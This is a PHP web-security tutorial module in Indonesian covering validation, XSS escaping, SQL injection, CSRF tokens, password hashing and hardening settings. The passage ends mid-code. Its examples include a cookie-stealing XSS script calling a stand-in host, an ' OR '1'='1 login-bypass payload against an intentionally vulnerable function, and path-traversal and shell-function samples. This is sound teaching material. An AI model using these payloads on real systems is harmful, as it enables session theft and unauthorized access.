# Modul 7: Dasar Keamanan Aplikasi Web

[← Modul 6: HTTP, Request Handling, Cookie & Session](06-http-request-handling.md) · [Daftar Isi](README.md#daftar-isi) · [Modul 8: Database: PDO, MySQLi, ORM & Migrations →](08-database.md)

**Isi modul ini**

- [Teori](#teori)
  - [7.1 Pola Pikir Keamanan](#71-pola-pikir-keamanan)
  - [7.2 Input Validation](#72-input-validation)
  - [7.3 Sanitization Techniques](#73-sanitization-techniques)
  - [7.4 XSS Prevention](#74-xss-prevention)
  - [7.5 SQL Injection](#75-sql-injection)
  - [7.6 CSRF Protection](#76-csrf-protection)
  - [7.7 Password Hashing](#77-password-hashing)
  - [7.8 Auth Mechanisms](#78-auth-mechanisms)
  - [7.9 Kerentanan Umum Lain](#79-kerentanan-umum-lain)
  - [7.10 Security Headers dan Konfigurasi `php.ini`](#710-security-headers-dan-konfigurasi-phpini)
- [Praktik](#praktik)
  - [Validasi dengan `filter_var` dan Validator Sendiri](#validasi-dengan-filter_var-dan-validator-sendiri)
  - [Mencegah XSS dengan Output Escaping](#mencegah-xss-dengan-output-escaping)
  - [SQL Injection: Serangan dan Pencegahan dengan Prepared Statement](#sql-injection-serangan-dan-pencegahan-dengan-prepared-statement)
  - [Perlindungan CSRF dengan Token](#perlindungan-csrf-dengan-token)
  - [Password Hashing, Verifikasi, dan Rehash](#password-hashing-verifikasi-dan-rehash)
  - [Token Acak, Perbandingan Aman, dan Rate Limiting Sederhana](#token-acak-perbandingan-aman-dan-rate-limiting-sederhana)
  - [Command Injection dan Path Traversal](#command-injection-dan-path-traversal)
- [Latihan](#latihan)

---


## Teori

### 7.1 Pola Pikir Keamanan

Prinsip yang membingkai seluruh modul ini:

1. **Jangan percaya input apa pun** dari luar: `$_GET`, `$_POST`, `$_COOKIE`, `$_FILES`, `$_SERVER['HTTP_*']`, body JSON, data dari API pihak ketiga, bahkan data di database yang berasal dari pengguna.
2. **Validasi saat masuk, escape saat keluar.** Validasi menolak data yang salah bentuk; *escaping* membuat data aman untuk konteks tujuan (HTML, SQL, shell, URL, JSON).
3. **Defense in depth**: banyak lapisan perlindungan, sehingga satu kegagalan tidak langsung berarti kebobolan.
4. **Least privilege**: akun database dan proses PHP hanya memiliki izin yang dibutuhkan.
5. **Fail secure**: bila ada keraguan, tolak. Jangan menampilkan detail error kepada pengguna di production.
6. **Perbarui**: PHP dan dependency yang usang adalah sumber kerentanan paling umum. Jalankan versi PHP yang masih didukung ([Modul 1](01-pengenalan.md#13-php-versions-and-features)) dan audit dependency dengan `composer audit` ([Modul 11](11-composer-framework.md)).

Daftar acuan risiko web yang paling umum: **OWASP Top 10** (owasp.org/Top10). Contoh di modul ini mencakup kategori *Injection*, *Cross-Site Scripting*, *Broken Access Control*, *Cryptographic Failures*, dan *Authentication Failures*.

### 7.2 Input Validation

**Validasi** memeriksa bahwa data memenuhi aturan: tipe, rentang, panjang, format, dan aturan bisnis. Lakukan di **server**. Pendekatan terbaik adalah **allowlist** (hanya terima yang jelas valid) daripada *blocklist* (tolak yang tampak jahat).

Alat bawaan PHP: ekstensi **filter**.

| Fungsi / filter | Kegunaan |
|---|---|
| `filter_var($x, FILTER_VALIDATE_INT, $opsi)` | Integer, dengan `min_range` / `max_range` |
| `FILTER_VALIDATE_FLOAT`, `FILTER_VALIDATE_BOOLEAN` | Float, boolean (`"yes"`, `"on"`, `"1"`, dst.) |
| `FILTER_VALIDATE_EMAIL` | Format email (hanya cek sintaks, bukan keberadaan alamat) |
| `FILTER_VALIDATE_URL`, `FILTER_VALIDATE_IP`, `FILTER_VALIDATE_DOMAIN` | URL, IP, domain |
| `FILTER_VALIDATE_REGEXP` | Pola kustom |
| `filter_input(INPUT_POST, 'k', ...)` | Ambil input terfilter langsung |
| `FILTER_NULL_ON_FAILURE` | Kembalikan `null` (bukan `false`) saat gagal, berguna untuk boolean |

Pegangan praktis:

- Bandingkan hasil `filter_var` dengan `=== false`, karena `0` adalah integer valid.
- Periksa **panjang** (`mb_strlen`), **tipe** (nilai dari `$_GET` bisa berupa array), dan **rentang**.
- Untuk daftar pilihan (status, peran), gunakan `in_array($nilai, $daftar, true)`.
- Pada aplikasi besar, validasi dipusatkan di kelas validator atau komponen framework (`Illuminate\Validation`, `symfony/validator`, [Modul 11](11-composer-framework.md)).

### 7.3 Sanitization Techniques

**Sanitasi** mengubah data agar aman atau seragam (membuang atau menormalkan karakter). Bedakan dengan *escaping* (mengubah data untuk konteks output tertentu) dan *validasi* (menolak). Aturan umum: **lebih baik validasi dan escape daripada mengandalkan sanitasi**, karena sanitasi dapat diam-diam merusak data.

| Tujuan | Teknik |
|---|---|
| Hapus spasi berlebih | `trim()`, normalisasi spasi dengan `preg_replace('/\s+/u', ' ', $s)` |
| Normalisasi Unicode | `Normalizer::normalize($s)` (ekstensi `intl`) |
| Buang karakter kontrol | `preg_replace('/[\x00-\x08\x0B\x0C\x0E-\x1F\x7F]/', '', $s)` |
| Paksa tipe | `(int)`, `(float)`, `filter_var(..., FILTER_VALIDATE_*)` |
| Hapus tag HTML | `strip_tags()` (bukan pengganti escaping, mudah dilewati) |
| HTML terformat dari pengguna | Pustaka **HTMLPurifier** (allowlist tag dan atribut) |
| Nama file / slug | allowlist karakter: `preg_replace('/[^a-z0-9\-]+/', '-', strtolower($s))` |

> **Peringatan:** `FILTER_SANITIZE_STRING` sudah **deprecated** sejak PHP 8.1 dan `FILTER_SANITIZE_MAGIC_QUOTES` dihapus. Jangan dipakai.

### 7.4 XSS Prevention

**Cross-Site Scripting (XSS)** terjadi ketika data pengguna yang tidak di-escape ditampilkan di halaman sehingga browser korban mengeksekusinya sebagai JavaScript. Dampaknya: pencurian session, aksi atas nama korban, dan pengalihan ke situs palsu.

Jenis: **reflected** (lewat parameter URL), **stored** (tersimpan di database, mis. komentar), dan **DOM-based** (di JavaScript klien).

Pertahanan:

1. **Escape output sesuai konteks.** Di HTML: `htmlspecialchars($s, ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8')`. Bungkus dalam fungsi pendek `e()`. Template engine seperti **Blade** (`{{ $x }}`) dan **Twig** (`{{ x }}`) melakukannya otomatis; hati-hati pada sintaks *raw* (`{!! !!}`, `|raw`).
2. **Konteks lain butuh escaping lain**: atribut HTML (wajib `ENT_QUOTES`, dan beri tanda kutip pada atribut), URL (`rawurlencode`, `http_build_query`), JavaScript (`json_encode($x, JSON_HEX_TAG | JSON_HEX_AMP | JSON_HEX_APOS | JSON_HEX_QUOT)`), dan CSS (hindari memasukkan data pengguna).
3. **Validasi URL** yang dimasukkan pengguna: tolak skema `javascript:` dan `data:` pada `href`/`src` (allowlist `http`, `https`).
4. **Content Security Policy (CSP)** sebagai lapisan tambahan: `Content-Security-Policy: default-src 'self'; script-src 'self'`. Hindari `unsafe-inline`.
5. **Cookie `HttpOnly`** membuat session ID tidak terbaca skrip ([Modul 6](06-http-request-handling.md#610-cookies)).

### 7.5 SQL Injection

**SQL Injection** terjadi ketika input pengguna disambungkan langsung ke string SQL sehingga penyerang mengubah makna query, misalnya `' OR '1'='1`, untuk membaca, mengubah, atau menghapus data.

```php
// RENTAN: input digabung ke string SQL
$sql = "SELECT * FROM users WHERE email = '$email' AND password = '$pass'";
```

Pertahanan yang benar adalah **prepared statement dengan parameter terikat** (*bound parameters*): struktur SQL dan data dikirim terpisah sehingga data tidak pernah ditafsirkan sebagai SQL ([Modul 8](08-database.md)).

```php
$stmt = $pdo->prepare('SELECT * FROM users WHERE email = :email');
$stmt->execute(['email' => $email]);
```

Hal yang sering terlewat:

- **Nama tabel, nama kolom, dan arah `ORDER BY` tidak bisa di-bind.** Pakai **allowlist** (`in_array`), jangan pernah menyambung input langsung.
- `LIKE` perlu pola yang dibangun di PHP lalu di-bind (`'%' . $q . '%'`); escape `%` dan `_` bila perlu.
- Klausa `IN (...)` membutuhkan sejumlah placeholder `?` yang dibangkitkan dari jumlah elemen.
- Fungsi lama `mysql_*` sudah **dihapus**. `mysqli_real_escape_string` bukan pengganti prepared statement.
- Gunakan akun database dengan hak minimal (tanpa `DROP`, `FILE`, dan hak admin).

### 7.6 CSRF Protection

**Cross-Site Request Forgery (CSRF)** memaksa browser korban yang sedang login mengirim request tidak diinginkan ke situs Anda (misal transfer atau ganti email) lewat form atau gambar di situs penyerang. Browser otomatis menyertakan cookie session, sehingga server mengira itu aksi sah.

Pertahanan berlapis:

1. **Token CSRF** per session (atau per form): nilai acak yang disimpan di session, disisipkan ke form sebagai field tersembunyi, dan diverifikasi pada setiap request yang mengubah data (`POST`, `PUT`, `PATCH`, `DELETE`). Bandingkan dengan **`hash_equals()`**.
2. **Cookie `SameSite=Lax`** (atau `Strict`) agar cookie tidak dikirim pada request lintas situs.
3. **Jangan mengubah data lewat `GET`.**
4. **Periksa header `Origin`/`Referer`** (atau `Sec-Fetch-Site`) sebagai lapisan tambahan. Laravel 13 memformalkan ini dalam middleware `PreventRequestForgery` yang menambahkan verifikasi berbasis origin di samping token.
5. Untuk API berbasis token (`Authorization: Bearer ...`), CSRF tidak berlaku karena browser tidak mengirim header itu otomatis.

Framework modern sudah menyediakan ini (Laravel `@csrf`, Symfony `csrf_token()`); jangan menulis sendiri kecuali untuk belajar.

### 7.7 Password Hashing

**Jangan pernah** menyimpan password dalam bentuk teks asli, dan jangan memakai `md5()`, `sha1()`, atau `hash('sha256')` mentah untuk password: terlalu cepat sehingga mudah di-*brute force*. Gunakan fungsi bawaan yang lambat dan ber-*salt* otomatis:

| Fungsi | Kegunaan |
|---|---|
| `password_hash($pw, PASSWORD_DEFAULT)` | Membuat hash (default saat ini **bcrypt**; bisa berubah di versi mendatang) |
| `password_hash($pw, PASSWORD_ARGON2ID, [...])` | Argon2id (butuh PHP dibangun dengan dukungan Argon2; sangat dianjurkan bila tersedia) |
| `password_verify($pw, $hash)` | Memverifikasi (tahan *timing attack*) |
| `password_needs_rehash($hash, $algo, $opsi)` | Mendeteksi hash lama/parameter lemah, untuk di-*rehash* saat login |
| `password_get_info($hash)` | Info algoritma dan parameter |

Hash hasil `password_hash` sudah memuat algoritma, cost, dan salt dalam satu string (kolom database minimal **`VARCHAR(255)`**). Bcrypt hanya memakai **72 byte** pertama password. Argon2id tidak memiliki batas itu.

Aturan tambahan: minimal panjang (12 karakter atau lebih) lebih penting daripada aturan kompleksitas; izinkan password manager dan paste; periksa terhadap daftar password bocor bila mungkin; jangan batasi karakter. Untuk **enkripsi data** (bukan password), pakai ekstensi **Sodium** (`sodium_crypto_secretbox`) atau pustaka seperti `defuse/php-encryption`; jangan membuat algoritma sendiri.

### 7.8 Auth Mechanisms

| Mekanisme | Cara kerja | Catatan |
|---|---|---|
| **Session + cookie** | Login membuat session server; cookie berisi ID | Standar untuk web server-rendered ([Modul 6](06-http-request-handling.md#611-sessions)) |
| **Remember me** | Token acak panjang di cookie, **hash-nya** disimpan di database, dirotasi tiap dipakai | Jangan simpan user ID saja di cookie |
| **API token / Bearer** | Token di header `Authorization` | Simpan hash token di server; beri scope dan kadaluarsa |
| **JWT** | Token bertanda tangan berisi klaim | Verifikasi tanda tangan **dan algoritma**; jangan simpan data sensitif; sulit dicabut |
| **OAuth 2.0 / OpenID Connect** | Login lewat penyedia identitas (Google, Keycloak, dll.) | Gunakan pustaka teruji (`league/oauth2-client`); jangan implementasi manual |
| **MFA / TOTP / Passkeys (WebAuthn)** | Faktor tambahan | Sangat dianjurkan untuk akun penting |

Praktik wajib pada alur login:

- `session_regenerate_id(true)` setelah login berhasil dan setelah perubahan hak akses.
- Pesan error **generik** ("email atau password salah"), agar tidak membocorkan akun mana yang terdaftar.
- **Rate limiting** dan penguncian sementara untuk percobaan berulang (*brute force* dan *credential stuffing*).
- **Otorisasi** terpisah dari autentikasi: setelah tahu *siapa* pengguna, periksa *apa yang boleh* ia lakukan di **setiap** aksi (hindari *Insecure Direct Object Reference*: `/pesanan?id=123` harus mengecek bahwa pesanan 123 milik pengguna itu).
- Reset password: token acak, sekali pakai, kadaluarsa singkat, hash disimpan di server.

### 7.9 Kerentanan Umum Lain

| Kerentanan | Penjelasan singkat | Pencegahan |
|---|---|---|
| **Local/Remote File Inclusion** | `include $_GET['page']` | Jangan include dari input; pakai allowlist halaman |
| **Path traversal** | `../../etc/passwd` pada nama file | `realpath()` + cek prefix folder ([Modul 5](05-file-handling.md#56-path-dengan-aman)) |
| **Command injection** | `exec("ping " . $host)` | Hindari shell; bila terpaksa `escapeshellarg()` dan allowlist ([Modul 15](15-system-web-server.md)) |
| **Insecure deserialization** | `unserialize($dariUser)` memicu *object injection* | Pakai `json_decode`; atau `unserialize($x, ['allowed_classes' => false])` |
| **Open redirect** | `header('Location: ' . $_GET['next'])` | Hanya izinkan path internal atau allowlist host |
| **SSRF** | Server mengambil URL pilihan pengguna | Allowlist host, blokir IP privat/metadata cloud |
| **Mass assignment** | Seluruh `$_POST` disimpan ke model | Tentukan field yang boleh diisi secara eksplisit |
| **File upload berbahaya** | Upload `.php` ke folder web | Validasi MIME dari isi, nama acak, folder tanpa eksekusi ([Modul 6](06-http-request-handling.md#68-file-uploads)) |
| **Informasi bocor lewat error** | Stack trace tampil ke pengguna | `display_errors=Off` di production, log ke file |
| **Rahasia di repository** | `.env` atau kunci API ter-commit | Simpan di environment/secret manager; `.gitignore`; rotasi kunci yang bocor |
| **Random lemah** | `rand()`, `mt_rand()`, `uniqid()` untuk token | Pakai `random_bytes()` / `random_int()` |

### 7.10 Security Headers dan Konfigurasi `php.ini`

Header respons yang dianjurkan (bisa diatur di web server atau di PHP):

| Header | Fungsi |
|---|---|
| `Strict-Transport-Security: max-age=31536000; includeSubDomains` | Paksa HTTPS (HSTS) |
| `Content-Security-Policy: ...` | Batasi sumber skrip/gaya (mitigasi XSS) |
| `X-Content-Type-Options: nosniff` | Cegah browser menebak tipe konten |
| `X-Frame-Options: DENY` atau CSP `frame-ancestors 'none'` | Cegah *clickjacking* |
| `Referrer-Policy: strict-origin-when-cross-origin` | Batasi kebocoran URL |
| `Permissions-Policy: ...` | Batasi fitur browser (kamera, geolokasi) |

Pengaturan `php.ini` produksi yang relevan:

```ini
expose_php = Off
display_errors = Off
log_errors = On
error_reporting = E_ALL
session.use_strict_mode = 1
session.cookie_httponly = 1
session.cookie_secure = 1
session.cookie_samesite = Lax
allow_url_include = Off
allow_url_fopen = Off          ; kecuali memang diperlukan
disable_functions = exec,passthru,shell_exec,system,proc_open,popen   ; bila aplikasi tidak membutuhkannya
```

## Praktik

Semua contoh di bagian ini berjalan dari CLI (`php nama-file.php`) kecuali dinyatakan lain.

### Validasi dengan `filter_var` dan Validator Sendiri

```php
<?php
// validasi.php
declare(strict_types=1);

var_dump(filter_var("42", FILTER_VALIDATE_INT));
var_dump(filter_var("42abc", FILTER_VALIDATE_INT));
var_dump(filter_var("0", FILTER_VALIDATE_INT));                       // 0 valid, tetapi falsy!
var_dump(filter_var("150", FILTER_VALIDATE_INT, ['options' => ['min_range' => 1, 'max_range' => 120]]));
var_dump(filter_var("ani@contoh.test", FILTER_VALIDATE_EMAIL));
var_dump(filter_var("bukan-email", FILTER_VALIDATE_EMAIL));
var_dump(filter_var("https://php.net/manual", FILTER_VALIDATE_URL));
var_dump(filter_var("javascript://x/%0Aalert(1)", FILTER_VALIDATE_URL));  // lolos sintaks! cek skema sendiri
var_dump(filter_var("yes", FILTER_VALIDATE_BOOLEAN, FILTER_NULL_ON_FAILURE));
var_dump(filter_var("mungkin", FILTER_VALIDATE_BOOLEAN, FILTER_NULL_ON_FAILURE));
var_dump(filter_var("192.168.1.10", FILTER_VALIDATE_IP, FILTER_FLAG_NO_PRIV_RANGE));   // IP privat ditolak
var_dump(filter_var("8.8.8.8", FILTER_VALIDATE_IP, FILTER_FLAG_NO_PRIV_RANGE));

function urlAman(string $url): ?string
{
    $v = filter_var($url, FILTER_VALIDATE_URL);
    if ($v === false) return null;
    return in_array(parse_url($v, PHP_URL_SCHEME), ['http', 'https'], true) ? $v : null;
}
var_dump(urlAman("https://contoh.test/a"), urlAman("javascript://x/%0Aalert(1)"));

/** Validator kecil: aturan => daftar pesan error per field */
function validasi(array $data, array $aturan): array
{
    $error = [];
    foreach ($aturan as $field => $rules) {
        $nilai = $data[$field] ?? null;
        if (is_array($nilai)) {                    // ?password[]=a menghasilkan array
            $error[$field][] = "$field harus berupa teks";
            continue;
        }
        foreach ($rules as $rule) {
            if ($rule === 'wajib' && ($nilai === null || trim((string) $nilai) === '')) {
                $error[$field][] = "$field wajib diisi";
            } elseif (is_string($rule) && str_starts_with($rule, 'min:') && mb_strlen((string) $nilai) < (int) substr($rule, 4)) {
                $error[$field][] = "$field minimal " . substr($rule, 4) . " karakter";
            } elseif ($rule === 'email' && filter_var($nilai, FILTER_VALIDATE_EMAIL) === false) {
                $error[$field][] = "$field bukan email valid";
            }
        }
    }
    return $error;
}

echo json_encode(validasi(
    ['nama' => 'Al', 'email' => 'x', 'password' => ['a']],
    ['nama' => ['wajib', 'min:3'], 'email' => ['wajib', 'email'], 'password' => ['wajib', 'min:12']],
), JSON_PRETTY_PRINT), "\n";
```

Keluaran:

```
int(42)
bool(false)
int(0)
bool(false)
string(15) "ani@contoh.test"
bool(false)
string(22) "https://php.net/manual"
string(26) "javascript://x/%0Aalert(1)"
bool(true)
NULL
bool(false)
string(7) "8.8.8.8"
string(21) "https://contoh.test/a"
NULL
{
    "nama": [
        "nama minimal 3 karakter"
    ],
    "email": [
        "email bukan email valid"
    ],
    "password": [
        "password harus berupa teks"
    ]
}
```

Beberapa pelajaran dari keluaran ini: `filter_var("42abc", FILTER_VALIDATE_INT)` menghasilkan `false` (bukan `42`), dan nilai valid `0` bersifat falsy sehingga **selalu bandingkan dengan `=== false`**. Bentuk `javascript://x/%0Aalert(1)` **lolos** `FILTER_VALIDATE_URL` karena secara sintaks ia URL, sehingga skema harus diperiksa sendiri seperti pada `urlAman()`. Flag `FILTER_FLAG_NO_PRIV_RANGE` menolak IP privat (`192.168.x.x`) tetapi menerima IP publik, yang berguna untuk mengurangi risiko SSRF. Untuk `password`, `['a']` adalah *array* yang bisa muncul dari `?password[]=a`: itulah sebabnya tipe harus diperiksa lebih dulu.

### Mencegah XSS dengan Output Escaping

```php
<?php
// xss.php
declare(strict_types=1);

function e(?string $s): string
{
    return htmlspecialchars($s ?? '', ENT_QUOTES | ENT_SUBSTITUTE | ENT_HTML5, 'UTF-8');
}

$komentar = '<script>fetch("https://jahat.test/?c="+document.cookie)</script>';
$nama = '" onmouseover="alert(1)';
$url = 'javascript:alert(1)';

echo "TANPA escape : <p>$komentar</p>\n";
echo "DENGAN escape: <p>", e($komentar), "</p>\n\n";

echo "Atribut rentan : <input value=\"$nama\">\n";
echo "Atribut aman   : <input value=\"", e($nama), "\">\n\n";

function hrefAman(string $url): string
{
    $skema = parse_url($url, PHP_URL_SCHEME);
    return ($skema === null || in_array(strtolower($skema), ['http', 'https', 'mailto'], true)) ? $url : '#';
}
echo "Link aman      : <a href=\"", e(hrefAman($url)), "\">klik</a>\n";
echo "Link internal  : <a href=\"", e(hrefAman('/produk?id=5')), "\">produk</a>\n\n";

$data = ['pesan' => '</script><script>alert(1)</script>', 'n' => 5];
echo "Data ke JS     : <script>const d = ",
    json_encode($data, JSON_HEX_TAG | JSON_HEX_AMP | JSON_HEX_APOS | JSON_HEX_QUOT | JSON_THROW_ON_ERROR),
    ";</script>\n";

echo "Query string   : /cari?q=", rawurlencode('kopi & teh <b>'), "\n";
echo "http_build_query: ", http_build_query(['q' => 'a b', 'tag' => ['x', 'y']]), "\n";
```

Keluaran:

```
TANPA escape : <p><script>fetch("https://jahat.test/?c="+document.cookie)</script></p>
DENGAN escape: <p>&lt;script&gt;fetch(&quot;https://jahat.test/?c=&quot;+document.cookie)&lt;/script&gt;</p>

Atribut rentan : <input value="" onmouseover="alert(1)">
Atribut aman   : <input value="&quot; onmouseover=&quot;alert(1)">

Link aman      : <a href="#">klik</a>
Link internal  : <a href="/produk?id=5">produk</a>

Data ke JS     : <script>const d = {"pesan":"\u003C\/script\u003E\u003Cscript\u003Ealert(1)\u003C\/script\u003E","n":5};</script>
Query string   : /cari?q=kopi%20%26%20teh%20%3Cb%3E
http_build_query: q=a+b&tag%5B0%5D=x&tag%5B1%5D=y
```

Perhatikan konteks: nilai yang sama memerlukan escaping berbeda untuk HTML, atribut, `href`, JavaScript, dan URL. Tidak ada satu fungsi ajaib untuk semuanya.

### SQL Injection: Serangan dan Pencegahan dengan Prepared Statement

Contoh ini memakai **SQLite in-memory** lewat PDO sehingga tidak perlu menyiapkan database ([Modul 8](08-database.md) membahas PDO secara lengkap).

```php
<?php
// sqli.php
declare(strict_types=1);

$pdo = new PDO('sqlite::memory:', options: [
    PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION,
    PDO::ATTR_DEFAULT_FETCH_MODE => PDO::FETCH_ASSOC,
]);
$pdo->exec('CREATE TABLE users (id INTEGER PRIMARY KEY, email TEXT, password TEXT, admin INTEGER)');
$pdo->exec("INSERT INTO users (email, password, admin) VALUES ('ani@contoh.test', 'rahasia1', 0), ('admin@contoh.test', 'rahasia2', 1)");

function loginRentan(PDO $pdo, string $email, string $pass): bool
{
    $sql = "SELECT * FROM users WHERE email = '$email' AND password = '$pass'";   // JANGAN DITIRU
    return $pdo->query($sql)->fetch() !== false;
}

function loginAman(PDO $pdo, string $email, string $pass): bool
{
    $stmt = $pdo->prepare('SELECT * FROM users WHERE email = :email AND password = :pass');
    $stmt->execute(['email' => $email, 'pass' => $pass]);
    return $stmt->fetch() !== false;
}

$serangan = "' OR '1'='1";
echo "Login normal rentan  : ", var_export(loginRentan($pdo, 'ani@contoh.test', 'rahasia1'), true), "\n";
echo "Serangan vs rentan   : ", var_export(loginRentan($pdo, 'ani@contoh.test', $serangan), true), "\n";
echo "Serangan vs aman     : ", var_export(loginAman($pdo, 'ani@contoh.test', $serangan), true), "\n";
echo "Login normal aman    : ", var_export(loginAman($pdo, 'ani@contoh.test', 'rahasia1'), true), "\n";

// Tampilan query yang terbentuk
echo "SQL terbentuk        : SELECT * FROM users WHERE email = 'ani@contoh.test' AND password = '$serangan'\n\n";

// Nama kolom/arah urutan tidak bisa di-bind -> allowlist
function daftarUser(PDO $pdo, string $urutkan, string $arah): array
{
    $kolomBoleh = ['id', 'email'];
    $arahBoleh = ['ASC', 'DESC'];
    if (!in_array($urutkan, $kolomBoleh, true)) $urutkan = 'id';
    $arah = in_array(strtoupper($arah), $arahBoleh, true) ? strtoupper($arah) : 'ASC';
    return $pdo->query("SELECT id, email FROM users ORDER BY $urutkan $arah")->fetchAll();
}
echo json_encode(daftarUser($pdo, 'email; DROP TABLE users', 'desc')), "\n";

// IN (...) dengan placeholder dinamis, dan LIKE
$ids = [1, 2];
$ph = implode(',', array_fill(0, count($ids), '?'));
$stmt = $pdo->prepare("SELECT email FROM users WHERE id IN ($ph)");
$stmt->execute($ids);
echo json_encode($stmt->fetchAll(PDO::FETCH_COLUMN)), "\n";

$cari = 'admin';
$stmt = $pdo->prepare('SELECT email FROM users WHERE email LIKE :q');
$stmt->execute(['q' => '%' . $cari . '%']);
echo json_encode($stmt->fetchAll(PDO::FETCH_COLUMN)), "\n";
```

Keluaran:

```
Login normal rentan  : true
Serangan vs rentan   : true
Serangan vs aman     : false
Login normal aman    : true
SQL terbentuk        : SELECT * FROM users WHERE email = 'ani@contoh.test' AND password = '' OR '1'='1'

[{"id":2,"email":"admin@contoh.test"},{"id":1,"email":"ani@contoh.test"}]
["ani@contoh.test","admin@contoh.test"]
["admin@contoh.test"]
```

Versi rentan **lolos login tanpa mengetahui password** karena kondisi `OR '1'='1'` selalu benar. Versi aman memperlakukan seluruh string serangan sebagai **data** password yang tidak cocok. Pada contoh ini password disimpan teks biasa **hanya untuk mendemonstrasikan injeksi**; di aplikasi nyata, gunakan hash ([7.7](#77-password-hashing)).

### Perlindungan CSRF dengan Token

```php
<?php
// csrf.php
declare(strict_types=1);

final class Csrf
{
    public function __construct(private array &$session) {}

    public function token(): string
    {
        return $this->session['_csrf'] ??= bin2hex(random_bytes(32));
    }

    public function field(): string
    {
        return '<input type="hidden" name="_csrf" value="' . htmlspecialchars($this->token(), ENT_QUOTES) . '">';
    }

    public function valid(?string $dikirim): bool
    {
        return is_string($dikirim)
            && isset($this->session['_csrf'])
            && hash_equals($this->session['_csrf'], $dikirim);   // waktu konstan
    }
}

$session = [];                                // di aplikasi nyata: $_SESSION setelah session_start()
$csrf = new Csrf($session);

$tokenForm = $csrf->token();
echo "Panjang token  : ", strlen($tokenForm), " karakter hex\n";
echo "Field form     : ", strstr($csrf->field(), 'value="', true), 'value="...">', "\n";

echo "Form sah       : ", var_export($csrf->valid($tokenForm), true), "\n";
echo "Tanpa token    : ", var_export($csrf->valid(null), true), "\n";
echo "Token palsu    : ", var_export($csrf->valid(str_repeat('a', 64)), true), "\n";

// Pola penggunaan di handler:
function tanganiPost(Csrf $csrf, array $post): string
{
    if (!$csrf->valid($post['_csrf'] ?? null)) {
        // di aplikasi web: http_response_code(419);  (kode populer di Laravel untuk token kadaluarsa)
        return "Ditolak: token CSRF tidak valid";
    }
    return "Diproses";
}
echo tanganiPost($csrf, ['_csrf' => $tokenForm]), "\n";
echo tanganiPost($csrf, []), "\n";
```

Keluaran:

```
Panjang token  : 64 karakter hex
Field form     : <input type="hidden" name="_csrf" value="...">
Form sah       : true
Tanpa token    : false
Token palsu    : false
Diproses
Ditolak: token CSRF tidak valid
```

Token ini mengikat form ke session pengguna. Situs penyerang tidak tahu nilainya (dibatasi *same-origin policy*), sehingga form tiruan dari situs lain akan ditolak. Kombinasikan dengan `SameSite=Lax` pada cookie session.

### Password Hashing, Verifikasi, dan Rehash

```php
<?php
// password.php
declare(strict_types=1);

$password = 'kuda-biru-minum-kopi-9';

$hash = password_hash($password, PASSWORD_DEFAULT);
$info = password_get_info($hash);
echo "Algoritma      : ", $info['algoName'], " (", strlen($hash), " karakter)\n";
echo "Diawali        : ", substr($hash, 0, 4), "\n";
echo "Benar          : ", var_export(password_verify($password, $hash), true), "\n";
echo "Salah          : ", var_export(password_verify('salah', $hash), true), "\n";

$hash2 = password_hash($password, PASSWORD_DEFAULT);
echo "Salt unik      : ", var_export($hash !== $hash2, true), " (hash berbeda untuk password sama)\n";

// Hash lama dengan cost rendah -> perlu rehash
$lama = password_hash($password, PASSWORD_BCRYPT, ['cost' => 4]);
echo "Perlu rehash   : ", var_export(password_needs_rehash($lama, PASSWORD_BCRYPT, ['cost' => 12]), true), "\n";

// Pola login yang benar: verifikasi, lalu upgrade hash bila perlu
function login(string $input, string &$hashTersimpan): bool
{
    if (!password_verify($input, $hashTersimpan)) return false;
    if (password_needs_rehash($hashTersimpan, PASSWORD_BCRYPT, ['cost' => 12])) {
        $hashTersimpan = password_hash($input, PASSWORD_BCRYPT, ['cost' => 12]);   // simpan ke DB
        echo "  (hash di-upgrade ke cost 12)\n";
    }
    return true;
}
$berhasil = login($password, $lama);
echo "Login          : ", var_export($berhasil, true), "\n";
echo "Cost sekarang  : ", password_get_info($lama)['options']['cost'], "\n";

if (defined('PASSWORD_ARGON2ID')) {
    $a2 = password_hash($password, PASSWORD_ARGON2ID);
    echo "Argon2id       : ", substr($a2, 0, 10), "... verify=", var_export(password_verify($password, $a2), true), "\n";
} else {
    echo "Argon2id       : tidak tersedia pada build PHP ini\n";
}

// Batas bcrypt: hanya 72 byte pertama yang dihitung
$panjang = str_repeat('a', 72);
$h = password_hash($panjang, PASSWORD_BCRYPT);
echo "72 'a' + 'b' cocok dengan hash dari 72 'a': ", var_export(password_verify($panjang . 'b', $h), true), "\n";

// MD5 dan SHA-256 mentah TIDAK cocok untuk password
echo "md5('password')   : ", md5('password'), "\n";
```

Keluaran:

```
Algoritma      : bcrypt (60 karakter)
Diawali        : $2y$
Benar          : true
Salah          : false
Salt unik      : true (hash berbeda untuk password sama)
Perlu rehash   : true
  (hash di-upgrade ke cost 12)
Login          : true
Cost sekarang  : 12
Argon2id       : $argon2id$... verify=true
72 'a' + 'b' cocok dengan hash dari 72 'a': true
md5('password')   : 5f4dcc3b5aa765d61d8327deb882cf99
```

Baris `72 'a' + 'b'` membuktikan batas bcrypt: karakter setelah byte ke-72 **diabaikan**, sehingga password yang berbeda di bagian ekor tetap dianggap cocok. Karena itu **Argon2id** lebih aman untuk passphrase panjang. Nilai `md5('password')` adalah hash yang sangat dikenal: penyerang cukup mencarinya di tabel *rainbow*.

### Token Acak, Perbandingan Aman, dan Rate Limiting Sederhana

```php
<?php
// token.php
declare(strict_types=1);

echo "random_bytes(16) -> hex : ", strlen(bin2hex(random_bytes(16))), " karakter\n";
echo "random_int(1, 6)        : ", (random_int(1, 6) >= 1 ? "ok" : "?"), "\n";
echo "Token URL-safe          : ", strlen(rtrim(strtr(base64_encode(random_bytes(32)), '+/', '-_'), '=')), " karakter\n";

// Token reset password: simpan HASH token di database, kirim token asli ke email
$tokenUser = bin2hex(random_bytes(32));
$hashDb = hash('sha256', $tokenUser);
$input = $tokenUser;
echo "Token valid            : ", var_export(hash_equals($hashDb, hash('sha256', $input)), true), "\n";

// Rate limiter sederhana: maks N percobaan per jendela waktu (state di array; produksi: Redis/DB)
final class RateLimiter
{
    private array $percobaan = [];
    public function __construct(private int $maks, private int $detik) {}

    public function izinkan(string $kunci, int $sekarang): bool
    {
        $this->percobaan[$kunci] = array_values(array_filter(
            $this->percobaan[$kunci] ?? [],
            fn(int $t) => $t > $sekarang - $this->detik,
        ));
        if (count($this->percobaan[$kunci]) >= $this->maks) return false;
        $this->percobaan[$kunci][] = $sekarang;
        return true;
    }
}

$limiter = new RateLimiter(maks: 3, detik: 60);
$hasil = [];
